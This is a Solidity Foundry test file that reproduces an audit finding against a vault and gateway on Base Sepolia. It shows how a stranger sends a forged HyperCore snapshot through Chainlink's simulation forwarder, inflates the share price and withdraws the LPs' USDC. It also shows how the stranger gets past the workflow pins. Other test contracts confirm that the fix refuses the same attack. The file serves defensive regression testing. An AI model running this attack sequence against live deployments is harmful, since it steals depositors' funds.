// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {ReceiverTemplate} from "../../src/cre/ReceiverTemplate.sol";
import {HyperCoreGateway} from "../../src/remote/HyperCoreGateway.sol";
import {DeployHelpers} from "../../script/DeployHelpers.sol";
import {CreReport, IKeystoneForwarder} from "../utils/CreReport.sol";
import {SimulationForwarder} from "../utils/SimulationForwarder.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice Audit finding 1 (.solidity-auditor/runs/20261223-030250/full-report.md): the gateway's CRE path is only as
///         safe as the forwarder it trusts. Chainlink's simulation forwarder delivers anyone's report, so a gateway
///         that trusts it takes its snapshot, and with it the vault's share price, from anyone.
///         TrustingTheSimulationForwarderTest runs the attack on the stack as it was deployed before the fix;
///         DeployDefaultForwarderTest and CreForwarderOffTest run it after the fix, and it is refused.
/// @dev The forged-snapshot attack on the Base Sepolia shape of the system (RemoteBase). Chainlink's simulation
///      forwarder sits at its Base Sepolia address for anyone to call; each case sets the forwarder that RiskParams and
///      the gateway are deployed with.
abstract contract ForgedSnapshotBase is RemoteBase {
    /// @dev Chainlink's simulation forwarder on Base Sepolia (`creForwarder` in deployments/base-sepolia.json).
    address internal constant SIM_FORWARDER = 0x82300bd7c3958625581cc2F77bC6464dcEcDF3e5;
    /// @dev Any amount buys the attacker a share of the forged price.
    uint256 internal constant ATTACKER_DEPOSIT = 1000e6;
    /// @dev The hedge account's USDC on HyperCore as the forged snapshot reports it: a billion.
    int64 internal constant FORGED_ACCOUNT_VALUE = 1_000_000_000e6;
    /// @dev The same billion, as the vault counts it (`coreUsdc`, USDC 6 dec).
    uint256 internal constant FORGED_CORE_USDC = 1_000_000_000e6;

    address internal attacker = makeAddr("attacker");

    function setUp() public virtual override {
        creForwarder = _trustedForwarder(); // RemoteBase deploys RiskParams and the gateway with it
        super.setUp();
        vm.etch(SIM_FORWARDER, address(new SimulationForwarder()).code);
    }

    /// @dev The forwarder RiskParams and the gateway trust in this case.
    function _trustedForwarder() internal virtual returns (address);

    /// @dev The relayer's last snapshot, observed one block later, with a made-up HyperCore balance.
    function _forgedSnapshot() internal returns (HyperCoreGateway.Snapshot memory s) {
        _nextBlock(1);
        s = gateway.lastSnapshot();
        s.observedAt = uint64(vm.getBlockTimestamp());
        s.accountValue = FORGED_ACCOUNT_VALUE;
    }

    /// @dev Metadata that names no workflow anyone deployed.
    function _anyWorkflow() internal view returns (CreReport.Workflow memory) {
        return CreReport.Workflow({id: keccak256("any workflow"), name: bytes10("any name"), owner: attacker});
    }

    /// @dev The workflow execution id that `ReportProcessed` logs for this report.
    function _executionId(bytes memory report, CreReport.Workflow memory w) internal pure returns (bytes32) {
        return keccak256(abi.encode(report, w));
    }

    /// @dev `report` on the simulation forwarder from the current caller, with no signatures.
    function _reportThroughSimulationForwarder(address receiver, bytes memory report, CreReport.Workflow memory w)
        internal
    {
        bytes memory raw = CreReport.encode(_executionId(report, w), w, report);
        IKeystoneForwarder(SIM_FORWARDER).report(receiver, raw, "", new bytes[](0));
    }

    /// @dev The same, with a snapshot for the gateway.
    function _reportThroughSimulationForwarder(HyperCoreGateway.Snapshot memory s, CreReport.Workflow memory w)
        internal
    {
        _reportThroughSimulationForwarder(address(gateway), abi.encode(s), w);
    }
}

/// @notice The live stack as deployed before the fix: DeployRemote.s.sol pinned Chainlink's simulation forwarder in
///         RiskParams and the gateway on Base Sepolia, and `getForwarderAddress()` on both live contracts returns it
///         until the owner runs `scripts/base-stack.sh sepolia cre-forwarder off`.
contract TrustingTheSimulationForwarderTest is ForgedSnapshotBase {
    function _trustedForwarder() internal pure override returns (address) {
        return SIM_FORWARDER;
    }

    function test_strangerSetsTheSnapshotTheVaultPricesFrom() public {
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();
        uint256 assetsBefore = vault.totalAssets();
        uint256 coreBefore = vault.coreUsdc();

        vm.expectEmit(address(gateway));
        emit HyperCoreGateway.SnapshotPosted(
            SIM_FORWARDER, forged.observedAt, forged.szi, FORGED_ACCOUNT_VALUE, forged.oraclePx, 0
        );
        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());

        assertEq(
            gateway.lastSnapshot().accountValue, FORGED_ACCOUNT_VALUE, "the gateway serves the stranger's snapshot"
        );
        assertEq(vault.coreUsdc(), FORGED_CORE_USDC, "the vault counts the made-up balance as LP money");
        assertEq(vault.totalAssets(), assetsBefore - coreBefore + FORGED_CORE_USDC);
    }

    function test_strangerTakesTheLpsUsdc() public {
        uint256 lpShares = vault.balanceOf(lp);
        uint256 lpValueBefore = vault.previewRedeem(lpShares);
        usdc.mint(attacker, ATTACKER_DEPOSIT);
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();

        // one block, no role, no signature: deposit, post the snapshot, withdraw at the price it sets
        vm.startPrank(attacker);
        usdc.approve(address(vault), ATTACKER_DEPOSIT);
        vault.deposit(ATTACKER_DEPOSIT, attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());
        vault.withdraw(vault.maxWithdraw(attacker), attacker, attacker);
        vm.stopPrank();

        // maxWithdraw rounds through shares, so 1 wei stays behind
        assertApproxEqAbs(
            usdc.balanceOf(attacker), LP_DEPOSIT + ATTACKER_DEPOSIT, 1, "the stranger takes all idle USDC"
        );
        assertLe(usdc.balanceOf(address(vault)), 1);

        _post(gateway.executedNonce()); // the relayer's next true snapshot: the price is back, the USDC is not
        assertLe(vault.maxWithdraw(lp), 1, "nothing left for the LP to withdraw");
        assertGe(lpValueBefore - vault.previewRedeem(lpShares), LP_DEPOSIT, "the LP lost at least the cash deposit");
    }

    function test_pinningTheWorkflowDoesNotHelp() public {
        vm.startPrank(owner);
        gateway.setExpectedAuthor(makeAddr("workflowOwner"));
        gateway.setExpectedWorkflowId(keccak256("seiz3 base-feed"));
        gateway.setExpectedWorkflowName("base-feed");
        vm.stopPrank();
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();

        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());
        assertNotEq(gateway.lastSnapshot().accountValue, FORGED_ACCOUNT_VALUE, "the pins refuse unknown metadata");

        // but the forwarder hands on whatever metadata its caller wrote, so the stranger writes in the pinned workflow
        CreReport.Workflow memory pinned = CreReport.Workflow({
            id: gateway.getExpectedWorkflowId(),
            name: gateway.getExpectedWorkflowName(),
            owner: gateway.getExpectedAuthor()
        });
        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, pinned);
        assertEq(gateway.lastSnapshot().accountValue, FORGED_ACCOUNT_VALUE, "and the gateway takes it");
    }
}

/// @notice After the fix: RiskParams and the gateway trust `DeployHelpers.CRE_OFF`, an address nobody sends from. The
///         simulation forwarder delivers no report to either, and the relayer alone sets the vault's share price.
abstract contract ForwarderOffBase is ForgedSnapshotBase {
    function test_bothReceiversRefuseTheSimulationForwarder() public {
        assertEq(gateway.getForwarderAddress(), DeployHelpers.CRE_OFF);
        assertEq(risk.getForwarderAddress(), DeployHelpers.CRE_OFF);
        bytes memory snapshot = abi.encode(_forgedSnapshot());
        bytes memory marketReport = _openMarketReport();
        bytes memory notTheForwarder =
            abi.encodeWithSelector(ReceiverTemplate.InvalidSender.selector, SIM_FORWARDER, DeployHelpers.CRE_OFF);

        vm.startPrank(SIM_FORWARDER);
        vm.expectRevert(notTheForwarder);
        gateway.onReport("", snapshot);
        vm.expectRevert(notTheForwarder);
        risk.onReport("", marketReport);
        vm.stopPrank();
    }

    function test_strangersSnapshotIsRefused() public {
        HyperCoreGateway.Snapshot memory relayed = gateway.lastSnapshot();
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();
        CreReport.Workflow memory w = _anyWorkflow();
        uint256 assetsBefore = vault.totalAssets();

        // the forwarder swallows the gateway's revert and only logs it
        vm.expectEmit(SIM_FORWARDER);
        emit SimulationForwarder.ReportProcessed(
            address(gateway), _executionId(abi.encode(forged), w), CreReport.REPORT_ID, false
        );
        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, w);

        assertEq(abi.encode(gateway.lastSnapshot()), abi.encode(relayed), "the gateway keeps the relayer's snapshot");
        assertEq(vault.totalAssets(), assetsBefore, "the share price does not move");
    }

    function test_strangerCannotTakeTheLpsUsdc() public {
        uint256 lpShares = vault.balanceOf(lp);
        uint256 lpValueBefore = vault.previewRedeem(lpShares);
        usdc.mint(attacker, ATTACKER_DEPOSIT);
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();

        // the same steps that empty the vault while it trusts the simulation forwarder
        vm.startPrank(attacker);
        usdc.approve(address(vault), ATTACKER_DEPOSIT);
        vault.deposit(ATTACKER_DEPOSIT, attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());
        vault.withdraw(vault.maxWithdraw(attacker), attacker, attacker);
        vm.stopPrank();

        // the withdrawal prices the stranger's shares at the relayer's snapshot: their own deposit back, less the 1 wei
        // that maxWithdraw rounds away
        assertLe(usdc.balanceOf(attacker), ATTACKER_DEPOSIT, "no profit");
        assertApproxEqAbs(usdc.balanceOf(attacker), ATTACKER_DEPOSIT, 1, "the stranger only gets their deposit back");
        assertGe(usdc.balanceOf(address(vault)), LP_DEPOSIT, "the LP's USDC stays in the vault");
        assertGe(vault.previewRedeem(lpShares), lpValueBefore, "the LP loses nothing");
    }

    function test_strangersMarketReportIsRefused() public {
        (, uint64 observedBefore,) = risk.lastReport();
        bytes memory report = _openMarketReport();
        CreReport.Workflow memory w = _anyWorkflow();

        vm.expectEmit(SIM_FORWARDER);
        emit SimulationForwarder.ReportProcessed(address(risk), _executionId(report, w), CreReport.REPORT_ID, false);
        vm.prank(attacker);
        _reportThroughSimulationForwarder(address(risk), report, w);

        (, uint64 observedAfter,) = risk.lastReport();
        assertEq(observedAfter, observedBefore, "RiskParams keeps its last report");
    }

    function test_theRelayerStillPosts() public {
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();
        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());

        _post(gateway.executedNonce());
        HyperCoreGateway.Snapshot memory s = gateway.lastSnapshot();
        assertEq(s.observedAt, vm.getBlockTimestamp(), "the relayer's snapshot lands");
        assertEq(s.accountValue, int64(uint64(core.accountValue(hedge))), "with HyperCore's balance");
    }

    /// @dev A RiskParams report from a stranger: the market open, and no cap on liquidations.
    function _openMarketReport() internal view returns (bytes memory) {
        return abi.encode(true, type(uint256).max, uint64(vm.getBlockTimestamp()));
    }
}

/// @notice DeployRemote.s.sol with no CRE_* variable set, on Base Sepolia, where it used to pick the simulation
///         forwarder.
contract DeployDefaultForwarderTest is ForwarderOffBase {
    function _trustedForwarder() internal override returns (address) {
        vm.chainId(DeployHelpers.BASE_SEPOLIA_CHAIN_ID);
        return DeployHelpers.creForwarder({explicitForwarder: address(0), production: false, simulation: false});
    }
}

/// @notice The live stack after `scripts/base-stack.sh sepolia cre-forwarder off`: deployed trusting the simulation
///         forwarder, then the owner's two `setForwarderAddress(CRE_OFF)` transactions.
contract CreForwarderOffTest is ForwarderOffBase {
    function setUp() public override {
        super.setUp();
        vm.startPrank(owner);
        risk.setForwarderAddress(DeployHelpers.CRE_OFF);
        gateway.setForwarderAddress(DeployHelpers.CRE_OFF);
        vm.stopPrank();
    }

    function _trustedForwarder() internal pure override returns (address) {
        return SIM_FORWARDER;
    }
}
